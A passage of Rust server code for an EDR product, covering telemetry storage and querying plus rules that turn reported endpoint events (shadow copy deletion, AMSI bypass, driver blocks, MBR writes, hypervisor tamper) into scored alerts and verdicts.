                true
            })
            .take(limit)
            .cloned()
            .collect()
    }

    pub fn get_flows(&self, limit: usize, q: Option<&str>) -> Vec<StoredFlow> {
        let q_lower = q.map(|s| s.trim().to_lowercase()).filter(|s| !s.is_empty());

        if let Some(db) = self
            .db
            .as_ref()
            .filter(|_| q_lower.is_some() || limit > MAX_STORED_FLOWS)
        {
            match db.flows(limit, q_lower.as_deref()) {
                Ok(rows) => return rows,
                Err(e) => eprintln!("[EDR] flow history query failed ({e}); answering from memory"),
            }
        }

        let guard = match self.inner.read() {
            Ok(g) => g,
            Err(_) => return Vec::new(),
        };

        guard
            .flows
            .iter()
            .filter(|f| {
                if let Some(ref search) = q_lower {
                    let matches = f.process_name.to_lowercase().contains(search)
                        || f.src_ip.contains(search)
                        || f.dst_ip.contains(search)
                        || f.protocol.to_lowercase().contains(search)
                        || f.machine_id.to_lowercase().contains(search)
                        || f.hostname
                            .as_deref()
                            .map_or(false, |h| h.to_lowercase().contains(search))
                        || f.dns_query
                            .as_deref()
                            .map_or(false, |d| d.to_lowercase().contains(search))
                        || f.url
                            .as_deref()
                            .map_or(false, |u| u.to_lowercase().contains(search))
                        || f.http_method
                            .as_deref()
                            .map_or(false, |m| m.to_lowercase().contains(search))
                        || f.ja3
                            .as_deref()
                            .map_or(false, |j| j.to_lowercase().contains(search))
                        || f.ja3s
                            .as_deref()
                            .map_or(false, |j| j.to_lowercase().contains(search))
                        || f.pid.to_string().contains(search);
                    if !matches {
                        return false;
                    }
                }
                true
            })
            .take(limit)
            .cloned()
            .collect()
    }

    pub fn get_threats(&self, limit: usize) -> Vec<StoredThreat> {
        if let Some(db) = self.db.as_ref().filter(|_| limit > MAX_STORED_THREATS) {
            match db.threats(limit) {
                Ok(rows) => return rows,
                Err(e) => {
                    eprintln!("[EDR] threat history query failed ({e}); answering from memory")
                }
            }
        }
        let guard = match self.inner.read() {
            Ok(g) => g,
            Err(_) => return Vec::new(),
        };
        guard.threats.iter().take(limit).cloned().collect()
    }

    /// Stores lossless raw EDR / SysOps events into SQLite (no dedupe, no pruning)
    /// and updates the rolling live memory window.
    pub fn add_edr_events(&self, machine_id: &str, records: &[EdrEventRecord]) -> usize {
        if records.is_empty() {
            return 0;
        }
        let machine: String = machine_id.chars().take(128).collect();
        let now_dt = Utc::now();
        let now_iso = now_dt.to_rfc3339();
        let now_ts = now_dt.timestamp().max(0) as u64;

        let mut items: Vec<StoredEdrEvent> = records
            .iter()
            .filter(|r| !r.event_type.trim().is_empty())
            .map(|r| {
                let proc_name = if r.process_name.is_empty() && !r.exe_path.is_empty() {
                    r.exe_path
                        .rsplit(['\\', '/'])
                        .next()
                        .unwrap_or("")
                        .to_string()
                } else {
                    r.process_name.clone()
                };
                StoredEdrEvent {
                    id: 0,
                    timestamp: if r.timestamp == 0 {
                        now_ts
                    } else {
                        r.timestamp
                    },
                    time_iso: if r.time_iso.is_empty() {
                        now_iso.clone()
                    } else {
                        r.time_iso.clone()
                    },
                    machine_id: machine.clone(),
                    event_type: r.event_type.clone(),
                    pid: r.pid,
                    process_name: proc_name,
                    exe_path: r.exe_path.clone(),
                    details: r.details.clone(),
                    raw: r.raw.clone(),
                }
            })
            .collect();
        let count = items.len();
        if count == 0 {
            return 0;
        }

        if let Ok(mut g) = self.inner.write() {
            let stored = match self.db.as_ref().map(|db| db.insert_edr_events(&mut items)) {
                Some(Ok(())) => true,
                Some(Err(e)) => {
                    eprintln!("[EDR] could not store {count} EDR events in SQLite: {e}");
                    false
                }
                None => false,
            };
            let skip_mem = items.len().saturating_sub(MAX_STORED_EVENTS);
            for (idx, mut item) in items.into_iter().enumerate() {
                g.stats.total_events += 1;
                if item.event_type.starts_with("AGENT_") {
                    g.stats.total_sysops += 1;
                }
                if stored {
                    g.next_id = g.next_id.max(item.id);
                } else {
                    g.next_id += 1;
                    item.id = g.next_id;
                }
                if idx >= skip_mem {
                    g.events.push_front(item);
                    if g.events.len() > MAX_STORED_EVENTS {
                        g.events.pop_back();
                    }
                }
            }
        }
        count
    }

    pub fn get_edr_events(
        &self,
        limit: usize,
        event_type: Option<&str>,
        machine_id: Option<&str>,
        sysops_only: bool,
        q: Option<&str>,
    ) -> Vec<StoredEdrEvent> {
        let et_clean = event_type.map(str::trim).filter(|s| !s.is_empty());
        let mach_clean = machine_id.map(str::trim).filter(|s| !s.is_empty());
        let q_lower = q.map(|s| s.trim().to_lowercase()).filter(|s| !s.is_empty());

        let wants_history = et_clean.is_some()
            || mach_clean.is_some()
            || sysops_only
            || q_lower.is_some()
            || limit > MAX_STORED_EVENTS;
        if let Some(db) = self.db.as_ref().filter(|_| wants_history) {
            match db.edr_events(limit, et_clean, mach_clean, sysops_only, q_lower.as_deref()) {
                Ok(rows) => return rows,
                Err(e) => {
                    eprintln!("[EDR] EDR event history query failed ({e}); answering from memory")
                }
            }
        }

        let guard = match self.inner.read() {
            Ok(g) => g,
            Err(_) => return Vec::new(),
        };
        guard
            .events
            .iter()
            .filter(|ev| {
                if let Some(et) = et_clean {
                    let matched = et
                        .split(',')
                        .map(str::trim)
                        .filter(|s| !s.is_empty())
                        .any(|want| ev.event_type.eq_ignore_ascii_case(want));
                    if !matched {
                        return false;
                    }
                } else if sysops_only && !ev.event_type.starts_with("AGENT_") {
                    return false;
                }
                if let Some(m) = mach_clean {
                    if ev.machine_id != m {
                        return false;
                    }
                }
                if let Some(ref search) = q_lower {
                    let matches = ev.event_type.to_lowercase().contains(search)
                        || ev.process_name.to_lowercase().contains(search)
                        || ev.exe_path.to_lowercase().contains(search)
                        || ev.machine_id.to_lowercase().contains(search)
                        || ev.pid.to_string().contains(search)
                        || ev
                            .details
                            .as_deref()
                            .map_or(false, |d| d.to_lowercase().contains(search))
                        || ev.raw.to_string().to_lowercase().contains(search);
                    if !matches {
                        return false;
                    }
                }
                true
            })
            .take(limit)
            .cloned()
            .collect()
    }

    pub fn stream_export_edr_events_to(
        &self,
        event_type: Option<&str>,
        machine_id: Option<&str>,
        q: Option<&str>,
        limit: Option<usize>,
        w: &mut dyn std::io::Write,
    ) -> Result<u64, String> {
        let et_clean = event_type.map(str::trim).filter(|s| !s.is_empty());
        let mach_clean = machine_id.map(str::trim).filter(|s| !s.is_empty());
        let q_lower = q.map(|s| s.trim().to_lowercase()).filter(|s| !s.is_empty());
        let cap = limit.filter(|&n| n > 0);
        if let Some(db) = self.db.as_ref() {
            let mut write_err: Option<std::io::Error> = None;
            let n = db
                .stream_export_edr_events(et_clean, mach_clean, q_lower.as_deref(), cap, |line| {
                    if let Err(e) = w.write_all(line) {
                        write_err = Some(e);
                        return Err(());
                    }
                    Ok(())
                })
                .map_err(|e| e.to_string())?;
            if let Some(e) = write_err {
                return Err(e.to_string());
            }
            return Ok(n);
        }
        let guard = self
            .inner
            .read()
            .map_err(|_| "store lock poisoned".to_string())?;
        let mut n = 0u64;
        for ev in guard.events.iter().rev() {
            if cap.is_some_and(|c| n as usize >= c) {
                break;
            }
            if let Some(et) = et_clean {
                let matched = et
                    .split(',')
                    .map(str::trim)
                    .filter(|s| !s.is_empty())
                    .any(|want| ev.event_type.eq_ignore_ascii_case(want));
                if !matched {
                    continue;
                }
            }
            if mach_clean.is_some_and(|m| ev.machine_id != m) {
                continue;
            }
            if let Some(ref search) = q_lower {
                let matches = ev.event_type.to_lowercase().contains(search)
                    || ev.process_name.to_lowercase().contains(search)
                    || ev.exe_path.to_lowercase().contains(search)
                    || ev.machine_id.to_lowercase().contains(search)
                    || ev.pid.to_string().contains(search)
                    || ev
                        .details
                        .as_deref()
                        .map_or(false, |d| d.to_lowercase().contains(search))
                    || ev.raw.to_string().to_lowercase().contains(search);
                if !matches {
                    continue;
                }
            }
            if let Ok(line) = serde_json::to_vec(ev) {
                w.write_all(&line).map_err(|e| e.to_string())?;
                w.write_all(b"\n").map_err(|e| e.to_string())?;
                n += 1;
            }
        }
        Ok(n)
    }

    #[cfg(test)]
    pub fn export_edr_events(
        &self,
        event_type: Option<&str>,
        machine_id: Option<&str>,
    ) -> Result<(Vec<u8>, u64), String> {
        let mut out = Vec::new();
        let n = self.stream_export_edr_events_to(event_type, machine_id, None, None, &mut out)?;
        Ok((out, n))
    }

    pub fn add_system_report(&self, payload: &serde_json::Value) -> StoredSystemReport {
        let now_dt = Utc::now();
        let machine_id = payload
            .get("machine_id")
            .and_then(|v| v.as_str())
            .unwrap_or("unknown")
            .chars()
            .take(128)
            .collect::<String>();
        let time_iso = payload
            .get("timestamp")
            .and_then(|v| v.as_str())
            .filter(|s| !s.is_empty())
            .map(str::to_string)
            .unwrap_or_else(|| now_dt.to_rfc3339());
        let mut item = StoredSystemReport {
            id: 0,
            timestamp: now_dt.timestamp().max(0) as u64,
            time_iso,
            machine_id,
            hostname: payload
                .get("hostname")
                .and_then(|v| v.as_str())
                .unwrap_or("")
                .to_string(),
            os_version: payload
                .get("os_version")
                .and_then(|v| v.as_str())
                .unwrap_or("")
                .to_string(),
            monitored_processes_count: payload
                .get("monitored_processes_count")
                .and_then(|v| v.as_u64())
                .unwrap_or(0) as usize,
            rootkit_findings_count: payload
                .get("rootkit_findings_count")
                .and_then(|v| v.as_u64())
                .unwrap_or(0) as usize,
            payload: payload.clone(),
        };
        if let Ok(mut g) = self.inner.write() {
            let written = self.db.as_ref().map(|db| db.insert_system_report(&item));
            item.id = Self::assign_id(&mut g, written, "a system report");
            g.stats.total_system_reports += 1;
            g.system_reports.push_front(item.clone());
            if g.system_reports.len() > MAX_STORED_SYSTEM_REPORTS {
                g.system_reports.pop_back();
            }
        }
        item
    }

    pub fn get_system_reports(&self, limit: usize) -> Vec<StoredSystemReport> {
        if let Some(db) = self
            .db
            .as_ref()
            .filter(|_| limit > MAX_STORED_SYSTEM_REPORTS)
        {
            match db.system_reports(limit) {
                Ok(rows) => return rows,
                Err(e) => eprintln!(
                    "[EDR] system report history query failed ({e}); answering from memory"
                ),
            }
        }
        let guard = match self.inner.read() {
            Ok(g) => g,
            Err(_) => return Vec::new(),
        };
        guard.system_reports.iter().take(limit).cloned().collect()
    }

    pub fn get_behaviors_for_machine(&self, machine_id: &str, limit: usize) -> Vec<StoredBehavior> {
        let mid = machine_id.trim();
        if mid.is_empty() {
            return Vec::new();
        }
        let guard = match self.inner.read() {
            Ok(g) => g,
            Err(_) => return Vec::new(),
        };
        guard
            .behaviors
            .iter()
            .filter(|b| b.machine_id.eq_ignore_ascii_case(mid))
            .take(limit)
            .cloned()
            .collect()
    }

    pub fn get_flows_for_machine(&self, machine_id: &str, limit: usize) -> Vec<StoredFlow> {
        let mid = machine_id.trim();
        if mid.is_empty() {
            return Vec::new();
        }
        let guard = match self.inner.read() {
            Ok(g) => g,
            Err(_) => return Vec::new(),
        };
        guard
            .flows
            .iter()
            .filter(|f| f.machine_id.eq_ignore_ascii_case(mid))
            .take(limit)
            .cloned()
            .collect()
    }

    pub fn get_threats_for_machine(&self, machine_id: &str, limit: usize) -> Vec<StoredThreat> {
        let mid = machine_id.trim();
        if mid.is_empty() {
            return Vec::new();
        }
        let guard = match self.inner.read() {
            Ok(g) => g,
            Err(_) => return Vec::new(),
        };
        guard
            .threats
            .iter()
            .filter(|t| t.machine_id.eq_ignore_ascii_case(mid))
            .take(limit)
            .cloned()
            .collect()
    }

    pub fn get_system_reports_for_machine(
        &self,
        machine_id: &str,
        limit: usize,
    ) -> Vec<StoredSystemReport> {
        let mid = machine_id.trim();
        if mid.is_empty() {
            return Vec::new();
        }
        let guard = match self.inner.read() {
            Ok(g) => g,
            Err(_) => return Vec::new(),
        };
        guard
            .system_reports
            .iter()
            .filter(|r| r.machine_id.eq_ignore_ascii_case(mid))
            .take(limit)
            .cloned()
            .collect()
    }
}

#[derive(Debug, Deserialize)]
pub struct TelemetryQuery {
    pub limit: Option<usize>,
    pub risk: Option<String>,
    pub q: Option<String>,
}

/// Handler for POST /api/v1/edr/telemetry/behavior
pub async fn handle_edr_telemetry_behavior(
    State(app): State<Arc<AppState>>,
    ClientIp(client_ip): ClientIp,
    EdrVersion(edr_version): EdrVersion,
    Json(payload): Json<BehaviorTelemetryPayload>,
) -> impl IntoResponse {
    app.edr_telemetry.record_machine_presence_versioned(
        &payload.machine_id,
        client_ip.as_deref(),
        None,
        None,
        edr_version.as_deref(),
    );
    Json(ingest_behavior(&app.edr_telemetry, &app.events, payload))
}

/// Records one behavior record (EDR store + live feed) and returns the verdict
/// the client acts on. Shared by the dashboard and the public API routes.
/// Sources whose detection name is the title of a matched rule with a severity
/// of its own, carried in `risk_score` (Sigma level: critical 1.0, high 0.85,
/// medium 0.6, anything lower 0.3). For every other source a detection name is
/// a verdict the agent already acted on.
const GRADED_DETECTION_SOURCES: &[&str] = &[
    "sigma_event_log",
    "edr_telemetry_rule",
    "server_telemetry_rule",
];

const SERVER_ALERT_DEDUP_TTL: Duration = Duration::from_secs(60);
const SERVER_ALERT_DEDUP_CAP: usize = 8192;

static SERVER_ALERT_DEDUP: OnceLock<Mutex<HashMap<(String, String, u32, String), Instant>>> =
    OnceLock::new();

fn should_emit_server_alert(machine_id: &str, rule_name: &str, pid: u32, subject: &str) -> bool {
    let hub = SERVER_ALERT_DEDUP.get_or_init(|| Mutex::new(HashMap::new()));
    let Ok(mut map) = hub.lock() else {
        return true;
    };
    let now = Instant::now();
    if map.len() >= SERVER_ALERT_DEDUP_CAP {
        map.retain(|_, ts| now.duration_since(*ts) < SERVER_ALERT_DEDUP_TTL);
        if map.len() >= SERVER_ALERT_DEDUP_CAP {
            map.clear();
        }
    }
    let key = (
        machine_id.to_string(),
        rule_name.to_string(),
        pid,
        subject.to_ascii_lowercase(),
    );
    if let Some(prev) = map.get(&key) {
        if now.duration_since(*prev) < SERVER_ALERT_DEDUP_TTL {
            return false;
        }
    }
    map.insert(key, now);
    true
}

fn emit_server_rule_alert(
    store: &EdrTelemetryStore,
    events: &EventLog,
    machine_id: &str,
    pid: u32,
    process_name: &str,
    exe_path: &str,
    sha256: &str,
    subject: &str,
    rule_name: &str,
    risk_score: f32,
    indicators: Vec<String>,
    command_line: String,
    details: serde_json::Value,
) -> bool {
    if !should_emit_server_alert(machine_id, rule_name, pid, subject) {
        return false;
    }
    let payload = BehaviorTelemetryPayload {
        machine_id: machine_id.to_string(),
        timestamp: Utc::now().timestamp().max(0) as u64,
        pid,
        gid: pid as u64,
        process_name: if process_name.is_empty() {
            "unknown".to_string()
        } else {
            process_name.to_string()
        },
        exe_path: exe_path.to_string(),
        command_line,
        sha256: sha256.to_string(),
        parent_pid: None,
        parent_name: None,
        detection: rule_name.to_string(),
        source: "server_telemetry_rule".to_string(),
        risk_score,
        indicators,
        ops_summary: None,
        details,
    };
    let _ = ingest_behavior(store, events, payload);
    true
}

fn raw_first_str<'a>(raw: &'a serde_json::Value, pointers: &[&str]) -> &'a str {
    for ptr in pointers {
        if let Some(s) = raw.pointer(ptr).and_then(|v| v.as_str()) {
            let t = s.trim();
            if !t.is_empty() && t != "<undefined>" && t != "null" {
                return t;
            }
        }
    }
    ""
}

fn raw_first_u64(raw: &serde_json::Value, pointers: &[&str]) -> Option<u64> {
    for ptr in pointers {
        if let Some(v) = raw.pointer(ptr) {
            if let Some(n) = v.as_u64() {
                return Some(n);
            }
            if let Some(s) = v.as_str() {
                let t = s.trim();
                if let Some(hex) = t.strip_prefix("0x").or_else(|| t.strip_prefix("0X")) {
                    if let Ok(n) = u64::from_str_radix(hex, 16) {
                        return Some(n);
                    }
                } else if let Ok(n) = t.parse::<u64>() {
                    return Some(n);
                }
            }
        }
    }
    None
}

fn evaluate_server_edr_event(
    store: &EdrTelemetryStore,
    events: &EventLog,
    machine_id: &str,
    rec: &EdrEventRecord,
) {
    let sha256 = raw_first_str(
        &rec.raw,
        &["/hashes/sha256", "/process/imageFile/hash", "/file/hash"],
    );

    if let Some(imphash) = rec
        .raw
        .pointer("/hashes/imphash")
        .and_then(|v| v.as_str())
        .map(str::trim)
        .filter(|s| !s.is_empty())
    {
        if let Some(sig) = crate::imphash_sigs::lookup(imphash) {
            let rule_name = format!("Server.Imphash.{}", sig.threat);
            emit_server_rule_alert(
                store,
                events,
                machine_id,
                rec.pid,
                &rec.process_name,
                &rec.exe_path,
                sha256,
                imphash,
                &rule_name,
                0.90,
                vec![
                    format!("Imphash:{imphash}"),
                    format!("MatchedThreat:{}", sig.threat),
                    format!("EventType:{}", rec.event_type),
                ],
                format!(
                    "PE imphash {imphash} matched analyst signature {}",
                    sig.threat
                ),
                serde_json::json!({
                    "imphash": imphash,
                    "sig_sha256": sig.sha256,
                    "event_type": rec.event_type,
                }),
            );
        }
    }

    match rec.event_type.as_str() {
        "PROCESS_TAMPERING" => {
            let reason = raw_first_str(&rec.raw, &["/reason"]);
            let technique = raw_first_str(&rec.raw, &["/technique"]);
            emit_server_rule_alert(
                store,
                events,
                machine_id,
                rec.pid,
                &rec.process_name,
                &rec.exe_path,
                sha256,
                &rec.exe_path,
                "Server.EDR.ProcessTampering",
                1.00,
                vec![format!("Technique:{technique}"), format!("Reason:{reason}")],
                format!("Process tampering reported: {} ({reason})", rec.exe_path),
                rec.raw.clone(),
            );
        }
        "SHADOW_COPY_DELETE" | "VSS_SHADOW_COPY_DELETED" => {
            let subj = rec.details.as_deref().unwrap_or(&rec.exe_path);
            emit_server_rule_alert(
                store,
                events,
                machine_id,
                rec.pid,
                &rec.process_name,
                &rec.exe_path,
                sha256,
                subj,
                "Server.EDR.ShadowCopyDeletion",
                1.00,
                vec!["MITRE:T1490".to_string(), format!("ShadowCopy:{subj}")],
                format!("Volume Shadow Copy deletion observed: {subj}"),
                rec.raw.clone(),
            );
        }
        "DRIVER_LOADED" | "LLE_DRIVER_LOAD" | "DRIVER_MODIFIED" => {
            let drv = raw_first_str(
                &rec.raw,
                &[
                    "/driver_path",
                    "/driver/image",
                    "/file/rawPath",
                    "/file/abstractPath",
                    "/file/path",
                ],
            );
            let check = if drv.is_empty() {
                rec.details.as_deref().unwrap_or("")
            } else {
                drv
            };
            let sub_type = raw_first_str(&rec.raw, &["/subType"]);
            let drv_action = raw_first_str(&rec.raw, &["/driver/action"]);
            if sub_type.eq_ignore_ascii_case("HVCI_BLOCK")
                || drv_action.eq_ignore_ascii_case("BLOCK")
            {
                emit_server_rule_alert(
                    store,
                    events,
                    machine_id,
                    rec.pid,
                    &rec.process_name,
                    &rec.exe_path,
                    sha256,
                    check,
                    "Server.Sanctum.HvciDriverBlocked",
                    1.00,
                    vec!["MITRE:T1068".to_string(), format!("Driver:{check}")],
                    format!("Sanctum HVCI/blocklist blocked driver load: {check}"),
                    rec.raw.clone(),
                );
            }
        }
        "SANCTUM_GHOST_HUNT" => {
            let syscall = raw_first_str(&rec.raw, &["/syscall_name"]);
            let subj = if syscall.is_empty() {
                rec.exe_path.as_str()
            } else {
                syscall
            };
            emit_server_rule_alert(
                store,
                events,
                machine_id,
                rec.pid,
                &rec.process_name,
                &rec.exe_path,
                sha256,
                subj,
                "Server.Sanctum.DirectSyscallGhostHunt",
                1.00,
                vec!["MITRE:T1106".to_string(), format!("Syscall:{subj}")],
                format!("Sanctum detected direct syscall via Ghost Hunting: {subj}"),
                rec.raw.clone(),
            );
        }
        "SANCTUM_AMSI_BYPASS" => {
            let func = raw_first_str(&rec.raw, &["/function_name"]);
            let subj = if func.is_empty() {
                rec.exe_path.as_str()
            } else {
                func
            };
            emit_server_rule_alert(
                store,
                events,
                machine_id,
                rec.pid,
                &rec.process_name,
                &rec.exe_path,
                sha256,
                subj,
                "Server.Sanctum.AmsiBypass",
                1.00,
                vec!["MITRE:T1562.001".to_string(), format!("Function:{subj}")],
                format!("Sanctum detected kernel-verified AMSI bypass: {subj}"),
                rec.raw.clone(),
            );
        }
        "SANCTUM_HVCI_BLOCK" => {
            let drv = raw_first_str(
                &rec.raw,
                &[
                    "/driver/image",
                    "/file/rawPath",
                    "/file/abstractPath",
                    "/driver_path",
                ],
            );
            let check = if drv.is_empty() {
                rec.details.as_deref().unwrap_or(rec.exe_path.as_str())
            } else {
                drv
            };
            emit_server_rule_alert(
                store,
                events,
                machine_id,
                rec.pid,
                &rec.process_name,
                &rec.exe_path,
                sha256,
                check,
                "Server.Sanctum.HvciDriverBlocked",
                1.00,
                vec!["MITRE:T1068".to_string(), format!("Driver:{check}")],
                format!("Sanctum HVCI/blocklist blocked driver: {check}"),
                rec.raw.clone(),
            );
        }
        "SANCTUM_ETW_BLINDING" => {
            let subj = rec
                .details
                .as_deref()
                .unwrap_or("SanctumETWThreatIntelligence");
            emit_server_rule_alert(
                store,
                events,
                machine_id,
                rec.pid,
                &rec.process_name,
                &rec.exe_path,
                sha256,
                subj,
                "Server.Sanctum.EtwTiBlinding",
                1.00,
                vec!["MITRE:T1562.006".to_string(), format!("EtwBlinding:{subj}")],
                format!("Sanctum PPL runner reported ETW:TI blinding attempt: {subj}"),
                rec.raw.clone(),
            );
        }
        "SANCTUM_ETW_TI" => {
            let has_true = |ptrs: &[&str]| {
                ptrs.iter().any(|p| {
                    rec.raw.pointer(p).is_some_and(|v| {
                        v.as_bool()
                            .unwrap_or_else(|| v.as_u64().is_some_and(|n| n != 0))
                    })
                })
            };
            let is_remote = has_true(&["/remote", "/data/EtwThreatIntelligence/remote"]);
            let is_suspicious =
                has_true(&["/suspicious", "/data/EtwThreatIntelligence/suspicious"]);
            if is_remote || is_suspicious {
                let func = raw_first_str(
                    &rec.raw,
                    &["/function", "/data/EtwThreatIntelligence/function"],
                );
                let evt_name = raw_first_str(
                    &rec.raw,
                    &["/event_name", "/data/EtwThreatIntelligence/event_name"],
                );
                let subj = if !func.is_empty() { func } else { evt_name };
                let score = if is_remote { 0.95 } else { 0.85 };
                emit_server_rule_alert(
                    store,
                    events,
                    machine_id,
                    rec.pid,
                    &rec.process_name,
                    &rec.exe_path,
                    sha256,
                    subj,
                    "Server.Sanctum.EtwThreatIntel",
                    score,
                    vec!["MITRE:T1055".to_string(), format!("EtwTI:{subj}")],
                    format!("Sanctum ETW:TI flagged suspicious memory/injection operation: {subj}"),
                    rec.raw.clone(),
                );
            }
        }
        "MBR_SECTOR0_RAW_WRITE" => {
            let alert = raw_first_str(&rec.raw, &["/mbrAlert"]);
            let disk = raw_first_str(&rec.raw, &["/disk", "/path"]);
            let subj = if !rec.exe_path.is_empty() {
                rec.exe_path.as_str()
            } else if !alert.is_empty() {
                alert
            } else if !disk.is_empty() {
                disk
            } else {
                rec.details.as_deref().unwrap_or("PhysicalDrive0")
            };
            emit_server_rule_alert(
                store,
                events,
                machine_id,
                rec.pid,
                &rec.process_name,
                &rec.exe_path,
                sha256,
                subj,
                "Server.EDR.MbrSector0RawWrite",
                1.00,
                vec!["MITRE:T1561.002".to_string(), format!("MbrWrite:{subj}")],
                format!("MBRFilter intercepted direct Sector 0 MBR write: {subj}"),
                rec.raw.clone(),
            );
        }
        "MLE_HYPERVISOR_MSR_TAMPER" => {
            let msr = raw_first_u64(&rec.raw, &["/targetMsr", "/owlyHv/context"]).unwrap_or(0);
            let subj = format!("MSR 0x{msr:x}");
            emit_server_rule_alert(
                store,
                events,
                machine_id,
                rec.pid,
                &rec.process_name,
                &rec.exe_path,
                sha256,
                &subj,
                "Server.Hypervisor.SyscallMsrTamper",
                1.00,
                vec!["MITRE:T1014".to_string(), format!("TargetMsr:0x{msr:x}")],
                format!("Hypervisor detected unauthorized syscall MSR / EFER tamper: {subj}"),
                rec.raw.clone(),
            );
        }
        "MLE_HYPERVISOR_EPT_VIOLATION" => {
            let addr = raw_first_u64(&rec.raw, &["/owlyHv/memoryAddress"]).unwrap_or(0);
            let evt_type = raw_first_u64(&rec.raw, &["/owlyHook/eventType", "/owlyHookEventType"])
                .unwrap_or(0);
            let ctx = raw_first_u64(&rec.raw, &["/owlyHv/context"]).unwrap_or(0);
            let subj = format!("0x{addr:x}");
            emit_server_rule_alert(
                store,
                events,
                machine_id,
                rec.pid,
                &rec.process_name,
                &rec.exe_path,
                sha256,
                &subj,
                "Server.Hypervisor.EptViolation",
                0.90,
                vec![
                    "MITRE:T1014".to_string(),
                    format!("HypervisorEvent:0x{evt_type:x}"),
                    format!("Context:0x{ctx:x}"),
                ],
                format!("Hypervisor detected EPT violation or hidden hook event at {subj}"),
                rec.raw.clone(),
            );
        }
        "MLE_SECURITY_DRIVER_TAMPER" => {
            let cmd = raw_first_str(&rec.raw, &["/process/cmdLine"]);
            let subj = if cmd.is_empty() {
                rec.details.as_deref().unwrap_or(rec.exe_path.as_str())
            } else {
                cmd
            };
            emit_server_rule_alert(
                store,
                events,
                machine_id,
                rec.pid,
                &rec.process_name,
                &rec.exe_path,
                sha256,
                subj,
                "Server.EDR.SecurityDriverTamper",
                1.00,
                vec!["MITRE:T1562.001".to_string(), format!("Command:{subj}")],
                format!("Security driver unload/tamper command observed: {subj}"),
                rec.raw.clone(),
            );
        }
        _ => {}
    }
}

const MALICIOUS_RISK_SCORE: f32 = 0.75;
const SUSPICIOUS_RISK_SCORE: f32 = 0.40;

/// `(is_malicious, is_suspicious)` of a behavior report.
///
/// A named detection is malicious, except from a graded source: there the name
/// only says which rule matched, so the severity decides and a low / medium
/// match is suspicious, not malicious.
fn behavior_severity(payload: &BehaviorTelemetryPayload) -> (bool, bool) {
    let named_detection = !payload.detection.is_empty() && payload.detection != "Clean";
    let graded = GRADED_DETECTION_SOURCES
        .iter()
        .any(|s| payload.source.eq_ignore_ascii_case(s));

    let is_malicious = payload.risk_score >= MALICIOUS_RISK_SCORE || (named_detection && !graded);
    let is_suspicious = payload.risk_score >= SUSPICIOUS_RISK_SCORE
        || !payload.indicators.is_empty()
        || (named_detection && graded);
    (is_malicious, is_suspicious)
}

pub fn ingest_behavior(
    store: &EdrTelemetryStore,
    events: &EventLog,
    payload: BehaviorTelemetryPayload,
) -> serde_json::Value {
    if !payload.machine_id.trim().is_empty() {
        crate::app_stats::record_ping(
            "openedr-cloud",
            &format!("mid:{}", payload.machine_id.trim()),
        );
    }
    store.record_machine_presence(&payload.machine_id, None, None, None);
    let (is_malicious, is_suspicious) = behavior_severity(&payload);

    let verdict = if is_malicious {
        "malicious"
    } else if is_suspicious {
        "suspicious"
    } else {
        "clean"
    };

    let action = if is_malicious {
        "ask" // Prompt user on Pascal HIPS
    } else if is_suspicious {
        "ask"
    } else {
        "allow"
    };

    let threat_name = if !payload.detection.is_empty() && payload.detection != "Clean" {
        Some(payload.detection.clone())
    } else if let Some(first_indicator) = payload.indicators.first() {
        let clean_ind = first_indicator
            .chars()
            .map(|c| if c.is_alphanumeric() { c } else { '_' })
            .collect::<String>();
        Some(format!("EDR.Behavior.{}", clean_ind.trim_matches('_')))
    } else if is_malicious {
        if !payload.source.is_empty() && payload.source != "generic" {
            Some(format!("EDR.Threat.{}", payload.source))
        } else {
            Some("EDR.Behavior.Malicious".to_string())
        }
    } else if is_suspicious {
        Some("EDR.Behavior.Suspicious".to_string())
    } else {
        None
    };

    let indicators_str = if payload.indicators.is_empty() {
        "none".to_string()
    } else {
        payload.indicators.join(", ")
    };

    let detail_str = format!(
        "score:{:.2} indicators:[{}] cmd:{}",
        payload.risk_score, indicators_str, payload.command_line
    );

    // Save into dedicated EDR store
    store.add_behavior(payload.clone(), verdict.to_string(), threat_name.clone());

    // EDR behavior telemetry is not a blacklist source: it creates no URL or engine
    // verdict, only the telemetry record and the event below.

    // Also push to Live Feed EventLog
    events.add(Event {
        seq: 0,
        time: Utc::now(),
        kind: "edr_behavior".to_string(),
        session: None,
        client: Some(format!("PID:{}", payload.pid)),
        verdict: Some(verdict.to_string()),
        file: Some(format!("{} (PID:{})", payload.process_name, payload.pid)),
        size: None,
        ms: None,
        items: None,
        threat: threat_name.clone(),
        detail: Some(detail_str),
        sha256: if !payload.sha256.is_empty() {
            Some(payload.sha256.clone())
        } else {
            None
        },
        message: Some(format!(
            "Host:{} Source:{} Exe:{}",
            payload.machine_id, payload.source, payload.exe_path
        )),
        origin_type: Some("EDR-Behavior".to_string()),
    });

    serde_json::json!({
        "status": "ok",
        "verdict": verdict,
        "threat_name": threat_name,
        "action": action,
        "confidence": payload.risk_score,
        "reason": format!("Evaluated by Multron Server EDR engine (score: {:.2})", payload.risk_score),
        "need_sample": is_malicious
    })
}

/// Handler for POST /api/v1/edr/telemetry/network-flows
pub async fn handle_edr_telemetry_network_flows(
    State(app): State<Arc<AppState>>,
    ClientIp(client_ip): ClientIp,
    EdrVersion(edr_version): EdrVersion,
    Json(batch): Json<NetworkFlowBatch>,
) -> impl IntoResponse {
    let local_ip = batch
        .flows
        .iter()
        .find_map(|f| first_public_local_ip(&f.src_ip));
    app.edr_telemetry.record_machine_presence_versioned(
        &batch.machine_id,
        client_ip.as_deref(),
        local_ip.as_deref(),
        None,
        edr_version.as_deref(),
    );
    Json(ingest_flows(&app.edr_telemetry, &app.events, &batch))
}

/// Records a batch of network flows (EDR store + at most 5 live-feed lines).
pub fn ingest_flows(
    store: &EdrTelemetryStore,
    events: &EventLog,
    batch: &NetworkFlowBatch,
) -> serde_json::Value {
    if !batch.machine_id.trim().is_empty() {
        crate::app_stats::record_ping("openedr-cloud", &format!("mid:{}", batch.machine_id.trim()));
    }
    let local_ip = batch
        .flows
        .iter()
        .find_map(|f| first_public_local_ip(&f.src_ip));
    store.record_machine_presence(&batch.machine_id, None, local_ip.as_deref(), None);
    ingest_flows_with_lookup(store, events, batch, |flow| {
        crate::firewall_rules::lookup_tls_fingerprint(flow)
    })
}

fn ingest_flows_with_lookup(
    store: &EdrTelemetryStore,
    events: &EventLog,
    batch: &NetworkFlowBatch,
    tls_lookup: impl Fn(
        &crate::firewall_rules::TlsFlowView<'_>,
    ) -> Option<(
        &'static str,
        String,
        crate::firewall_rules::FirewallCheckResult,
    )>,
) -> serde_json::Value {
    let count = batch.flows.len();

